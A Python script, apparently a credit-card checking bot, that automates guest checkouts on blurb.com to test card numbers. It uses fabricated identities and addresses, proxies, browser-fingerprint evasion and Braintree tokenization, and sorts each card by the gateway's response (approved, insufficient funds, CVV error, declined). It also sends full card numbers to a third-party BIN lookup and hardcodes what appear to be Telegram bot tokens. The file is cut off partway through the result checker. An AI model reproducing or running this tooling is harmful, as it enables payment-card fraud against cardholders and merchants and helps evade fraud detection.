from curl_cffi import requests
from bs4 import BeautifulSoup
import random
import string
import base64
import json
import re
import os
import urllib3
import time
from datetime import datetime
from database import save_check_result, init_database
from utils.stealth import (
    get_random_user_agent,
    get_modern_sec_headers,
    get_canvas_fingerprint_headers,
    random_delay_sync,
    get_realistic_time_on_page,
    get_curl_cffi_impersonate,
    StealthSession,
    simulate_mouse_movement_delay,
    simulate_form_fill_delay
)

import requests as regular_requests
from requests.adapters import HTTPAdapter
from urllib3.util.retry import Retry

urllib3.disable_warnings(urllib3.exceptions.InsecureRequestWarning)

BIN_CACHE = {}

# ⛔ Blocked BINs - Gateway blocked list
BLOCKED_BINS = {
    '515462': 'This BIN is blocked by payment gateways'
}

BOT_CONTROL_TOKEN = os.getenv('BOT_CONTROL_TOKEN', '7681924314:AAGIjrG9gaupODMeVwxi2WqC6S1g_0gBiOw')
BOT_APPROVED_TOKEN = os.getenv('BOT_APPROVED_TOKEN', '5524998874:AAFPBmeYZmEf53-Rjrz8szNfMbtRhu-OcRQ')
ADMIN_USER_ID = int(os.getenv('ADMIN_USER_ID', '5548216456'))

USE_PROXY = True

# HTTP Proxy configuration from Replit Secrets (single URL)
HTTP_PROXY_URL = os.getenv('HTTP_PROXY_URL', '')

PROXY_CONFIG = {
    'http': HTTP_PROXY_URL,
    'https': HTTP_PROXY_URL
} if USE_PROXY and HTTP_PROXY_URL else None

def create_proxy_session():
    """Create a requests session with proper SSL and proxy configuration"""
    session = regular_requests.Session()
    
    # Disable SSL warnings and verification
    session.verify = False
    
    # Set proxy
    if PROXY_CONFIG:
        session.proxies.update(PROXY_CONFIG)
    
    # Configure HTTPAdapter with connection pooling (no auto-retry to avoid SSL issues)
    adapter = HTTPAdapter(
        max_retries=0,  # Disable auto-retry, use manual retry in safe_request
        pool_connections=5,
        pool_maxsize=10,
        pool_block=False
    )
    
    session.mount("http://", adapter)
    session.mount("https://", adapter)
    
    return session

# Create shared session for all requests
SHARED_REQUEST_SESSION = create_proxy_session()

PRODUCTS = [
    {
        'name': 'Le Tourbillon de l\'Imaginaire',
        'slug': 'le-tourbillon-de-l-imaginaire',
        'id': '12056628',
        'guts_id': '12810400',
        'cover_design_id': '12906477'
    },
    {
        'name': 'Stella',
        'slug': 'stella',
        'id': '12056619',
        'guts_id': '12810391',
        'cover_design_id': '12906468'
    },
    {
        'name': 'David Romero\'s Corpse Planet Book 1',
        'slug': 'david-romero-s-corpse-planet-book-1',
        'id': '12572187',
        'guts_id': '12810391',
        'cover_design_id': '12906468'
    },
    {
        'name': 'Heart is Yours Winter',
        'slug': 'heart-is-yours-winter',
        'id': '12585966',
        'guts_id': '13340450',
        'cover_design_id': '13435963'
    },
    {
        'name': 'Hearts Turning',
        'slug': 'hearts-turning',
        'id': '11672443',
        'guts_id': '12425513',
        'cover_design_id': '12522007'
    },
    {
        'name': 'K-pop Dream Cycle',
        'slug': 'k-pop-dream-cycle',
        'id': '12589476',
        'guts_id': '13344020',
        'cover_design_id': '13439481'
    },
    {
        'name': 'Dreamscape',
        'slug': 'dreamscape',
        'id': '12584394',
        'guts_id': '13338800',
        'cover_design_id': '13434390'
    },
    {
        'name': 'Bright Hope November 2025',
        'slug': 'bright-hope-november-2025',
        'id': '12595010',
        'guts_id': '13349635',
        'cover_design_id': '13445018'
    },
    {
        'name': 'Santiago de Chile',
        'slug': 'santiago-de-chile',
        'id': '10625270',
        'guts_id': '11354584',
        'cover_design_id': '11446047'
    },
    {
        'name': 'Sea People and Cowboys',
        'slug': 'sea-people-and-cowboys',
        'id': '12577905',
        'guts_id': '13332248',
        'cover_design_id': '13427901'
    },
    {
        'name': 'International Journal of Business Pedagogy',
        'slug': 'international-journal-of-business-pedagogy',
        'id': '12565915',
        'guts_id': '13320248',
        'cover_design_id': '13415911'
    }
]

def is_valid_response_url(url):
    """
    Check if response URL is from blurb.com (not proxy redirect)
    Returns True if valid, False if proxy redirect detected
    """
    if not url:
        return False
    
    url_lower = str(url).lower()
    
    if 'blurb.com' in url_lower:
        return True
    
    if 'ip-api.com' in url_lower:
        print("⚠️  PROXY REDIRECT DETECTED: Request went to ip-api.com instead of blurb.com")
        return False
    
    print(f"⚠️  UNEXPECTED URL: {url}")
    return False

def validate_card_format(cc_number, exp_month, exp_year, cvv):
    """
    Validate card format and expiration date
    Returns (is_valid, error_message)
    """
    try:
        if not cc_number or not exp_month or not exp_year or not cvv:
            return False, "Missing card information"
        
        if not cc_number.isdigit():
            return False, "Invalid card format - Card number must be digits only"
        
        if len(cc_number) < 13 or len(cc_number) > 19:
            return False, "Invalid card format - Card number must be 13-19 digits"
        
        if not exp_month.isdigit() or not cvv.isdigit():
            return False, "Invalid format - Month and CVV must be digits"
        
        month = int(exp_month)
        if month < 1 or month > 12:
            return False, "Invalid expiration month (must be 01-12)"
        
        year_str = exp_year
        if len(year_str) == 2:
            year = int('20' + year_str)
        elif len(year_str) == 4:
            year = int(year_str)
        else:
            return False, "Invalid year format (use 2 or 4 digits)"
        
        current_date = datetime.now()
        current_year = current_date.year
        current_month = current_date.month
        
        if year < current_year or (year == current_year and month < current_month):
            return False, "Card expired"
        
        if year > current_year + 20:
            return False, "Invalid expiration year (too far in future)"
        
        return True, "Valid"
        
    except Exception as e:
        return False, f"Validation error: {str(e)}"

def retry_request(func, max_retries=3, delay=2):
    """
    Retry a request function with exponential backoff
    """
    for attempt in range(max_retries):
        try:
            return func()
        except (requests.exceptions.Timeout, requests.exceptions.ConnectionError) as e:
            if attempt == max_retries - 1:
                raise
            wait_time = delay * (2 ** attempt)
            print(f"⚠️ Request failed (attempt {attempt + 1}/{max_retries}): {str(e)}")
            print(f"⏳ Retrying in {wait_time} seconds...")
            time.sleep(wait_time)
    return None

def safe_request(request_func, max_retries=50, delay=1, step_name="Request"):
    """
    Execute a request with intelligent retry logic
    Args:
        request_func: Function that returns a response object
        max_retries: Maximum number of retries (default 50, prevents infinite loops)
        delay: Delay in seconds between retries
        step_name: Name of the step for logging
    Returns:
        Response object (retries intelligently until status is 200)
    """
    attempt = 0
    while attempt < max_retries:
        attempt += 1
        try:
            response = request_func()
            
            if response.status_code == 200:
                return response
            else:
                print(f"\n⚠️ {step_name} returned status {response.status_code} (Attempt #{attempt}/{max_retries})")
                
                # Log response body for debugging (first 500 chars)
                if attempt == 1:
                    try:
                        response_text = response.text[:500]
                        print(f"Response preview: {response_text}")
                    except:
                        pass
                
                # Stop retry after 5 attempts for 402 errors
                if response.status_code == 402 and attempt >= 5:
                    print(f"❌ {step_name} failed: Merchant returned 402 Payment Required")
                    print("This usually means the product is unavailable or proxy is blocked")
                    return None
                
                # Stop retry after max_retries reached
                if attempt >= max_retries:
                    print(f"❌ {step_name} failed: Max retries ({max_retries}) reached with status {response.status_code}")
                    return None
                
                print(f"🔄 Retrying... ({attempt}/{max_retries})")
                time.sleep(2)
                    
        except (requests.exceptions.Timeout, requests.exceptions.ConnectionError) as e:
            print(f"\n⚠️ {step_name} connection error (Attempt #{attempt}/{max_retries}): {str(e)}")
            if attempt >= max_retries:
                print(f"❌ {step_name} failed: Max retries reached")
                return None
            print(f"🔄 Retrying in 2 seconds...")
            time.sleep(2)
                
        except Exception as e:
            print(f"\n⚠️ {step_name} unexpected error (Attempt #{attempt}/{max_retries}): {str(e)}")
            if attempt >= max_retries:
                print(f"❌ {step_name} failed: Max retries reached")
                return None
            print(f"🔄 Retrying in 2 seconds...")
            time.sleep(2)
    
    print(f"❌ {step_name} failed: Max retries ({max_retries}) exceeded")
    return None

def add_to_cart(session, token, product):
    url = f"https://www.blurb.com/carts/add_to_cart/{product['id']}-{product['slug']}"
    
    # ✅ STEALTH: Use session headers for consistency
    headers = session.get_headers()
    headers.update({
        'Host': 'www.blurb.com',
        'Origin': 'https://www.blurb.com',
        'Referer': f"https://www.blurb.com/b/{product['id']}-{product['slug']}",
        'Accept': 'application/json, text/javascript, */*; q=0.01',
        'X-NewRelic-ID': 'UwMHUEVQCwAG',
        'X-Requested-With': 'XMLHttpRequest',
    })
    
    data = {
        'authenticity_token': token,
        'guts_id': product['guts_id'],
        'id': product['id'],
        'book_id': product['id'],
        'cover_design_id': product['cover_design_id'],
        'cart-item-set': 'pdf',
        'quantity': '1'
    }
    
    print(f"\n[Step 2] Adding '{product['name']}' to cart...")
    print("=" * 60)
    
    response = safe_request(
        lambda: SHARED_REQUEST_SESSION.post(url, data=data, headers=headers, timeout=15),
        max_retries=3,
        delay=1,
        step_name="Add to cart"
    )
    
    if response:
        print(f"Response Length: {len(response.content)} bytes")
        print("Successfully added to cart!")
        print("=" * 60)
    else:
        print("=" * 60)
    
    return response

def update_cart(session, token, product):
    url = "https://www.blurb.com/carts/update_cart"
    
    # ✅ STEALTH: Use session headers for consistency
    headers = session.get_headers()
    headers.update({
        'Host': 'www.blurb.com',
        'Origin': 'https://www.blurb.com',
        'Referer': f"https://www.blurb.com/b/{product['id']}-{product['slug']}",
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    })
    
    data = {
        'authenticity_token': token,
        'checkout': 'Checkout'
    }
    
    print("\n[Step 3] Updating cart and proceeding to checkout...")
    print("=" * 60)
    
    response = safe_request(
        lambda: SHARED_REQUEST_SESSION.post(url, data=data, headers=headers, timeout=15),
        max_retries=3,
        delay=1,
        step_name="Update cart"
    )
    
    if response:
        print(f"Response Length: {len(response.content)} bytes")
        print(f"Final URL: {response.url}")
        print("Successfully updated cart and proceeding to checkout!")
        print("=" * 60)
    else:
        print("=" * 60)
    
    return response

def guest_login(session, token, email):
    url = "https://www.blurb.com/my/checkout/guest_login"
    
    # ✅ STEALTH: Use session headers for consistency
    headers = session.get_headers()
    headers.update({
        'Host': 'www.blurb.com',
        'Origin': 'https://www.blurb.com',
        'Referer': 'https://www.blurb.com/my/checkout/login',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    })
    
    data = {
        'authenticity_token': token,
        'email_signup_source': 'naps',
        'guest_email': email
    }
    
    print("\n[Step 4] Guest login with email...")
    print(f"Email: {email}")
    print("=" * 60)
    
    response = safe_request(
        lambda: SHARED_REQUEST_SESSION.post(url, data=data, headers=headers, timeout=15),
        step_name="Guest login"
    )
    
    if response:
        print(f"Status Code: {response.status_code}")
        print(f"Response Length: {len(response.content)} bytes")
        print(f"Final URL: {response.url}")
        print("Successfully logged in as guest!")
        print("=" * 60)
    
    return response

def generate_random_email():
    username = ''.join(random.choices(string.ascii_lowercase + string.digits, k=10))
    return f"{username}@gmail.com"

def generate_random_name():
    first_names = [
        'John', 'Michael', 'David', 'James', 'Robert', 'William', 'Richard', 'Thomas', 'Charles', 'Daniel',
        'Christopher', 'Matthew', 'Andrew', 'Joseph', 'Ryan', 'Brandon', 'Jason', 'Justin', 'Sarah', 'Jessica',
        'Ashley', 'Emily', 'Olivia', 'Emma', 'Sophia', 'Isabella', 'Mia', 'Charlotte', 'Amelia', 'Harper',
        'Evelyn', 'Abigail', 'Madison', 'Elizabeth', 'Sofia', 'Avery', 'Ella', 'Scarlett', 'Grace', 'Chloe',
        'Victoria', 'Riley', 'Aria', 'Lily', 'Aubrey', 'Zoey', 'Penelope', 'Lillian', 'Addison', 'Layla',
        'Natalie', 'Camila', 'Hannah', 'Brooklyn', 'Zoe', 'Nora', 'Leah', 'Savannah', 'Audrey', 'Claire',
        'Eleanor', 'Skylar', 'Ellie', 'Samantha', 'Stella', 'Anna', 'Caroline', 'Aaliyah', 'Kennedy', 'Kinsley',
        'Allison', 'Maya', 'Sarah', 'Madelyn', 'Adeline', 'Alexa', 'Ariana', 'Elena', 'Gabriella', 'Naomi',
        'Alice', 'Sadie', 'Hailey', 'Eva', 'Emilia', 'Autumn', 'Quinn', 'Nevaeh', 'Piper', 'Ruby',
        'Serenity', 'Willow', 'Everly', 'Cora', 'Kaylee', 'Lydia', 'Aubree', 'Arianna', 'Eliana', 'Peyton',
        'Melanie', 'Gianna', 'Isabelle', 'Julia', 'Valentina', 'Nova', 'Clara', 'Vivian', 'Reagan', 'Mackenzie'
    ]
    
    last_names = [
        'Smith', 'Johnson', 'Williams', 'Brown', 'Jones', 'Garcia', 'Miller', 'Davis', 'Rodriguez', 'Martinez',
        'Anderson', 'Taylor', 'Thomas', 'Moore', 'Jackson', 'Martin', 'Lee', 'Thompson', 'White', 'Harris',
        'Sanchez', 'Clark', 'Ramirez', 'Lewis', 'Robinson', 'Walker', 'Young', 'Allen', 'King', 'Wright',
        'Scott', 'Torres', 'Nguyen', 'Hill', 'Flores', 'Green', 'Adams', 'Nelson', 'Baker', 'Hall',
        'Rivera', 'Campbell', 'Mitchell', 'Carter', 'Roberts', 'Gomez', 'Phillips', 'Evans', 'Turner', 'Diaz',
        'Parker', 'Cruz', 'Edwards', 'Collins', 'Reyes', 'Stewart', 'Morris', 'Morales', 'Murphy', 'Cook',
        'Rogers', 'Gutierrez', 'Ortiz', 'Morgan', 'Cooper', 'Peterson', 'Bailey', 'Reed', 'Kelly', 'Howard',
        'Ramos', 'Kim', 'Cox', 'Ward', 'Richardson', 'Watson', 'Brooks', 'Chavez', 'Wood', 'James',
        'Bennett', 'Gray', 'Mendoza', 'Ruiz', 'Hughes', 'Price', 'Alvarez', 'Castillo', 'Sanders', 'Patel',
        'Myers', 'Long', 'Ross', 'Foster', 'Jimenez', 'Powell', 'Jenkins', 'Perry', 'Russell', 'Sullivan',
        'Bell', 'Coleman', 'Butler', 'Henderson', 'Barnes', 'Gonzales', 'Fisher', 'Vasquez', 'Simmons', 'Romero'
    ]
    return random.choice(first_names), random.choice(last_names)

def generate_random_phone():
    area_code = random.randint(200, 999)
    prefix = random.randint(200, 999)
    line = random.randint(1000, 9999)
    return f"{area_code}-{prefix}-{line}"

def generate_random_us_address():
    """
    Generate random US address with street, city, state, and ZIP code
    Returns: (street, city, state_code, zip_code)
    """
    streets = [
        '110 W 3rd St', '245 Park Ave', '1500 Broadway', '789 5th Ave', '456 Elm St',
        '234 Main St', '890 Oak Ave', '567 Maple Dr', '123 Pine Rd', '678 Cedar Ln',
        '345 Washington St', '901 Lincoln Ave', '432 Jefferson Blvd', '765 Madison Ave', '234 Market St',
        '678 Sunset Blvd', '123 Hollywood Blvd', '456 Vine St', '789 Wilshire Blvd', '234 Santa Monica Blvd',
        '890 Ocean Ave', '345 Rodeo Dr', '567 Melrose Ave', '123 Mulholland Dr', '456 Beverly Dr',
        '789 La Brea Ave', '234 Fairfax Ave', '890 Ventura Blvd', '345 Sepulveda Blvd', '567 Vermont Ave',
        '123 Western Ave', '456 Crenshaw Blvd', '789 Central Ave', '234 Figueroa St', '890 Spring St',
        '345 Hope St', '567 Grand Ave', '123 Flower St', '456 Hill St', '789 Olive St',
        '234 Broadway St', '890 Wall St', '345 State St', '567 Church St', '123 Court St',
        '456 Franklin St', '789 Liberty St', '234 Union St', '890 Water St', '345 Canal St',
        '567 Pearl St', '123 Riverside Dr', '456 Lexington Ave', '789 3rd Ave', '234 2nd Ave',
        '890 1st Ave', '345 Avenue A', '567 York Ave', '123 Columbus Ave', '456 Amsterdam Ave',
        '789 West End Ave', '234 Riverside Blvd', '890 Central Park West', '345 Central Park South', '567 Park Place',
        '123 Atlantic Ave', '456 Pacific St', '789 Bergen St', '234 Dean St', '890 President St',
        '345 Carroll St', '567 Union St', '123 Sackett St', '456 Degraw St', '789 Warren St',
        '234 Baltic St', '890 Butler St', '345 Douglass St', '567 Wyckoff St', '123 3rd St',
        '456 4th St', '789 7th St', '234 9th St', '890 Prospect Park West', '345 Plaza St',
        '567 Eastern Pkwy', '123 Empire Blvd', '456 Flatbush Ave', '789 Church Ave', '234 Beverly Rd',
        '890 Cortelyou Rd', '345 Ditmas Ave', '567 Newkirk Ave', '123 Foster Ave', '456 Avenue H',
        '789 Avenue J', '234 Avenue M', '890 Kings Hwy', '345 Quentin Rd', '567 Avenue U'
    ]
    
    us_cities_states = [
        ('New York', 'ny', '10012'),
        ('Los Angeles', 'ca', '90012'),
        ('Chicago', 'il', '60601'),
        ('Houston', 'tx', '77001'),
        ('Phoenix', 'az', '85001'),
        ('Philadelphia', 'pa', '19102'),
        ('San Antonio', 'tx', '78201'),
        ('San Diego', 'ca', '92101'),
        ('Dallas', 'tx', '75201'),
        ('San Jose', 'ca', '95101'),
        ('Austin', 'tx', '78701'),
        ('Jacksonville', 'fl', '32099'),
        ('Fort Worth', 'tx', '76101'),
        ('Columbus', 'oh', '43085'),
        ('Charlotte', 'nc', '28201'),
        ('San Francisco', 'ca', '94102'),
        ('Indianapolis', 'in', '46201'),
        ('Seattle', 'wa', '98101'),
        ('Denver', 'co', '80201'),
        ('Boston', 'ma', '02101'),
        ('Nashville', 'tn', '37201'),
        ('Portland', 'or', '97201'),
        ('Las Vegas', 'nv', '89101'),
        ('Detroit', 'mi', '48201'),
        ('Memphis', 'tn', '38101'),
        ('Louisville', 'ky', '40201'),
        ('Baltimore', 'md', '21201'),
        ('Milwaukee', 'wi', '53201'),
        ('Albuquerque', 'nm', '87101'),
        ('Tucson', 'az', '85701'),
        ('Fresno', 'ca', '93701'),
        ('Sacramento', 'ca', '95814'),
        ('Mesa', 'az', '85201'),
        ('Kansas City', 'mo', '64101'),
        ('Atlanta', 'ga', '30301'),
        ('Omaha', 'ne', '68101'),
        ('Colorado Springs', 'co', '80901'),
        ('Raleigh', 'nc', '27601'),
        ('Miami', 'fl', '33101'),
        ('Cleveland', 'oh', '44101')
    ]
    
    street = random.choice(streets)
    city, state, zip_code = random.choice(us_cities_states)
    
    return street, city, state, zip_code

def edit_address(session, token, first_name, last_name, phone):
    url = "https://www.blurb.com/my/checkout/edit_address?return=billing&type=billing"
    
    street, city, state, zip_code = generate_random_us_address()
    
    # ✅ STEALTH: Use session headers for consistency
    headers = session.get_headers()
    headers.update({
        'Host': 'www.blurb.com',
        'Origin': 'https://www.blurb.com',
        'Referer': 'https://www.blurb.com/my/checkout/new_address?return=billing&type=billing',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    })
    
    data = {
        'authenticity_token': token,
        'address[first_name]': first_name,
        'address[last_name]': last_name,
        'address[company_name]': '',
        'address[country_id]': 'us',
        'address[street1]': street,
        'address[po_box_or_apo]': '0',
        'address[street2]': '',
        'address[city]': city,
        'address[state_id]': state,
        'address[zip]': zip_code,
        'address[phone]': phone,
        'guest_password': '123456789',
        'commit': 'Continue'
    }
    
    print("\n[Step 5] Editing billing address...")
    print(f"Name: {first_name} {last_name}")
    print(f"Phone: {phone}")
    print(f"Address: {street}, {city}, {state.upper()} {zip_code}")
    print("=" * 60)
    
    response = safe_request(
        lambda: SHARED_REQUEST_SESSION.post(url, data=data, headers=headers, timeout=15),
        step_name="Edit address"
    )
    
    if response:
        print(f"Response Length: {len(response.content)} bytes")
        print(f"Final URL: {response.url}")
        
        if not is_valid_response_url(response.url):
            print("❌ Proxy redirect detected - Request failed")
            print("=" * 60)
            return None, None
        
        address_id = None
        print("Successfully edited billing address!")
        
        soup = BeautifulSoup(response.content, 'html.parser')
        address_input = soup.find('input', attrs={'name': 'billing_address_id', 'type': 'hidden'})
        if address_input and hasattr(address_input, 'get'):
            address_id = address_input.get('value', '')
            if address_id:
                print(f"Address ID: {address_id}")
        
        print("=" * 60)
        return response, address_id
    
    return None, None

def submit_billing(session, token, address_id):
    url = "https://www.blurb.com/my/checkout/billing"
    
    # ✅ STEALTH: Use session headers for consistency
    headers = session.get_headers()
    headers.update({
        'Host': 'www.blurb.com',
        'Origin': 'https://www.blurb.com',
        'Referer': 'https://www.blurb.com/my/checkout/billing',
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
    })
    
    data = {
        'authenticity_token': token,
        'payment_option': 'Credit card',
        'promotional_code': '',
        'billing_address_id': address_id,
        'payment_option_value': 'credit_card'
    }
    
    print("\n[Step 6] Submitting billing information...")
    print(f"Address ID: {address_id}")
    print(f"Payment Option: Credit card")
    print("=" * 60)
    
    response = safe_request(
        lambda: SHARED_REQUEST_SESSION.post(url, data=data, headers=headers, timeout=15),
        step_name="Submit billing"
    )
    
    if response:
        print(f"Response Length: {len(response.content)} bytes")
        print(f"Final URL: {response.url}")
        print("Successfully submitted billing information!")
        print("=" * 60)
    
    return response

def get_authorization_token(session, session_id):
    url = "https://www.blurb.com/my/checkout/place_order"
    
    # ✅ STEALTH: Use session headers for consistency
    headers = session.get_headers()
    headers.update({
        'Accept': 'text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,image/apng,*/*;q=0.8',
        'Pragma': 'no-cache',
        'Cache-Control': 'no-cache',
    })
    
    print("\n[Step 7] Getting authorization token from place_order page...")
    print("=" * 60)
    
    response = safe_request(
        lambda: SHARED_REQUEST_SESSION.get(url, headers=headers, timeout=15),
        step_name="Get authorization"
    )
    
    authorization_fingerprint = None
    if response:
        source = response.text
        
        auth_match = re.search(r'authorization:\s*"([^"]+)"', source)
        if auth_match:
            auth_encoded = auth_match.group(1)
            print(f"Encoded Authorization: {auth_encoded[:50]}...")
            
            try:
                auth_decoded = base64.b64decode(auth_encoded).decode('utf-8')
                auth_json = json.loads(auth_decoded)
                
                authorization_fingerprint = auth_json.get('authorizationFingerprint', '')
                if authorization_fingerprint:
                    print(f"Authorization Fingerprint: {authorization_fingerprint[:50]}...")
                    print("Successfully extracted authorization token!")
                else:
                    print("Warning: authorizationFingerprint not found in decoded data")
                    
            except Exception as e:
                print(f"Error decoding authorization: {e}")
        else:
            print("Warning: Authorization string not found in page source")
        
        print("=" * 60)
    
    return response, authorization_fingerprint

def tokenize_card(session, session_id, authorization, cc_number, exp_month, exp_year, cvv):
    url = "https://payments.braintree-api.com/graphql"
    
    # ✅ STEALTH: Use session headers for consistency
    headers = session.get_headers()
    headers.update({
        'Authorization': f'Bearer {authorization}',
        'Braintree-Version': '2018-05-10',
        'Content-Type': 'application/json',
        'Host': 'payments.braintree-api.com',
        'Origin': 'https://assets.braintreegateway.com',
        'Referer': 'https://assets.braintreegateway.com/',
        'Accept': 'application/json',
    })
    
    payload = {
        "clientSdkMetadata": {
            "source": "client",
            "integration": "dropin2",
            "sessionId": session_id
        },
        "query": "mutation TokenizeCreditCard($input: TokenizeCreditCardInput!) {   tokenizeCreditCard(input: $input) {     token     creditCard {       bin       brandCode       last4       binData {         prepaid         healthcare         debit         durbinRegulated         commercial         payroll         issuingBank         countryOfIssuance         productId       }     }   } }",
        "variables": {
            "input": {
                "creditCard": {
                    "number": cc_number,
                    "expirationMonth": exp_month,
                    "expirationYear": exp_year,
                    "cvv": cvv,
                    "billingAddress": {
                        "postalCode": "10011"
                    }
                },
                "options": {
                    "validate": False
                }
            }
        },
        "operationName": "TokenizeCreditCard"
    }
    
    print("\n[Step 8] Tokenizing credit card...")
    print(f"Card: ****{cc_number[-4:]}")
    print(f"Exp: {exp_month}/{exp_year}")
    print("=" * 60)
    
    try:
        def make_request():
            return SHARED_REQUEST_SESSION.post(url, json=payload, headers=headers, timeout=15)
        
        response = retry_request(make_request, max_retries=3, delay=1)
        
        if not response:
            print("❌ Failed after all retries")
            print("=" * 60)
            return None, None, None
        
        print(f"Status Code: {response.status_code}")
        print(f"Response Length: {len(response.content)} bytes")
        
        token = None
        device_data = None
        if response.status_code == 200:
            try:
                response_json = response.json()
                token = response_json.get('data', {}).get('tokenizeCreditCard', {}).get('token', '')
                if token:
                    print(f"Payment Token: {token[:50]}...")
                    print("Successfully tokenized credit card!")
                    
                    # Generate device_data for fraud detection
                    # Format: {"device_session_id": "...", "fraud_merchant_id": null, "correlation_id": "..."}
                    device_data_dict = {
                        "device_session_id": session_id,
                        "fraud_merchant_id": None,
                        "correlation_id": str(random.randint(1000000000000, 9999999999999))
                    }
                    device_data = json.dumps(device_data_dict)
                    print(f"Device Data Generated: {device_data_dict}")
                else:
                    print("Warning: Token not found in response")
                    errors = response_json.get('errors', [])
                    if errors:
                        print(f"Errors: {errors}")
            except Exception as e:
                print(f"Error parsing response: {e}")
        else:
            print(f"Failed to tokenize card. Status: {response.status_code}")
        
        print("=" * 60)
        return response, token, device_data
        
    except requests.exceptions.RequestException as e:
        print(f"Error tokenizing card: {e}")
        return None, None, None

def get_card_info(cc_number):
    bin_number = cc_number[:6]
    
    # ⛔ Check if BIN is blocked
    if bin_number in BLOCKED_BINS:
        print("\n[Step 11] Getting card information...")
        print("=" * 60)
        print(f"⛔ BIN {bin_number} is BLOCKED: {BLOCKED_BINS[bin_number]}")
        print("=" * 60)
        return {'country': 'N/A', 'cardBrandSlug': 'N/A', 'cardType': 'N/A', 'cardCategory': 'N/A', 'bankName': 'BLOCKED', 'blocked': True}
    
    if bin_number in BIN_CACHE:
        print("\n[Step 11] Getting card information...")
        print("=" * 60)
        print(f"🚀 BIN Cache HIT! Using cached info for BIN {bin_number}")
        cached_info = BIN_CACHE[bin_number]
        print(f"Country: {cached_info.get('country', 'N/A')} ({cached_info.get('countryCode', 'N/A')})")
        print(f"Card Brand: {cached_info.get('cardBrandSlug', 'N/A')}")
        print(f"Card Type: {cached_info.get('cardType', 'N/A')}")
        print(f"Card Category: {cached_info.get('cardCategory', 'N/A')}")
        print(f"Bank: {cached_info.get('bankName', 'N/A')}")
        print("=" * 60)
        return cached_info
    
    bin_lookup_url = f"https://payment.smart-glocal.com/api/apm/card/{cc_number}/eyJib3RJZCI6NTMxNDY1MzQ4MSwiYm90QWNjb3VudCI6IjhmMDgyY2NhZDFjNGY2OWRiYzY3OGZhNDA5OTI0ZmI2Y2RlNWNjMTAiLCJjdXN0b21lcklkIjo2NDA2MTc0OTE0LCJjdXN0b21lckxvY2FsZSI6ImVuIiwicHVibGljVG9rZW4iOiJkNTVjNDk4OGVlNjg4MjQzYTY5NzcyNzc1NTVmNGI5ZTJkZTc3Y2MwY2Q1ZWZjMWYxNDUyYWVhMjljYWI0Y2IzIn0=/c1eb3d464b054cf03f532d45206a2891dfaa4ec86b3c8ee03ce5497328d4bcce"
    
    headers = {
        
        'Pragma': 'no-cache',
        'Accept': '*/*'
    }
    
    print("\n[Step 11] Getting card information...")
    print("=" * 60)
    
    try:
        response = safe_request(
            lambda: requests.get(bin_lookup_url, headers=headers, timeout=15, verify=False),
            step_name="BIN lookup"
        )
        
        if response:
            card_data = response.json()
            card_info_data = card_data.get('cardInfo', {})
            
            country = card_info_data.get('country', 'N/A')
            card_brand = card_info_data.get('cardBrandSlug', 'N/A')
            card_category = card_info_data.get('cardCategory', 'N/A')
            country_code = card_info_data.get('countryCode', 'N/A')
            card_type = card_info_data.get('cardType', 'N/A')
            bank_name = card_info_data.get('bankName', 'N/A')
            
            print(f"Country: {country} ({country_code})")
            print(f"Card Brand: {card_brand}")
            print(f"Card Type: {card_type}")
            print(f"Card Category: {card_category}")
            print(f"Bank: {bank_name}")
            print("=" * 60)
            
            card_info = {
                'country': country,
                'cardBrandSlug': card_brand,
                'cardCategory': card_category,
                'countryCode': country_code,
                'cardType': card_type,
                'bankName': bank_name
            }
            
            BIN_CACHE[bin_number] = card_info
            print(f"💾 BIN {bin_number} cached for future use")
            
            return card_info
            
    except Exception as e:
        print(f"Error getting card info: {e}")
        print("=" * 60)
        return None

def send_telegram_message(cc, month, year, cvv, result_status, response_msg, card_info, user_id=None):
    pass

def check_result(source, message):
    print("\n[Step 10] Checking transaction result...")
    print("=" * 60)
    
    source_lower = source.lower()
    message_lower = message.lower() if message else ""
    
    # SUCCESS - Braintree Approved (ONLY these two messages from Braintree)
    success_keywords = [
        "your order is complete",
        "an order confirmation email has been sent"
    ]
    
    for keyword in success_keywords:
        if keyword in source_lower or keyword in message_lower:
            print(f"✅ Result: SUCCESS (APPROVED)")
            print(f"Match: '{keyword}'")
            print("=" * 60)
            return "Approved", keyword
    
    # CVV - Insufficient Funds ONLY (Gateway Code: 2051)
    cvv_keywords = [
        "insufficient funds",
        "not sufficient funds",
        "lack of funds"
    ]
    
    for keyword in cvv_keywords:
        if keyword in source_lower or keyword in message_lower:
            print(f"💳 Result: CVV (INSUFFICIENT FUNDS)")
            print(f"Match: '{keyword}'")
            print("=" * 60)
            return "CVV", keyword
    
    # CCN - Security Code Error ONLY (Gateway Rejected: cvv)
    ccn_keywords = [
        "security code you provided has not been accepted",
        "cvv verification failed",
        "cvv you provided failed",
        "card security code",
        "security code does not match"
    ]
    
    for keyword in ccn_keywords:
        if keyword in source_lower or keyword in message_lower:
            print(f"🔒 Result: CCN (SECURITY CODE ERROR)")
            print(f"Match: '{keyword}'")
            print("=" * 60)
            return "CCN", keyword
    
    # POSTAL CODE - AVS Error (Gateway Rejected: avs)
    postal_keywords = [
        "postal code you provided has not been accepted",
        "street address and postal code do not match",
        "postal code failed validation",
        "avs failed"
    ]
    
    for keyword in postal_keywords:
        if keyword in source_lower or keyword in message_lower:
            print(f"📮 Result: POSTAL CODE ERROR")
            print(f"Match: '{keyword}'")
            print("=" * 60)
            return "PostalCode", keyword
    
    # DECLINED - Bank/Processor Declined (Codes: 2000, 2038, 2044, 2046, etc.)
    declined_keywords = [
        "your credit card's bank has declined",
        "card was declined",
        "card has been declined",
        "do not honor",
        "processor declined",
        "declined - call issuer",
        "transaction has been declined",
        "payment failed",
        "card_declined",
        "failedreceipt",
        "processingerror",
        "payment gateway is invalid",
        "transaction cannot be processed",
        "does not support this type of transaction",
        "unable to process your transaction at this time",
        "error processing your order",
        "error processing the order",
        "there was an error processing"
    ]
    
    for keyword in declined_keywords:
        if keyword in source_lower or keyword in message_lower:
            print(f"❌ Result: DECLINED")
            print(f"Match: '{keyword}'")
            print("=" * 60)
            return "Declined", keyword
    
    # UNKNOWN - Log for analysis
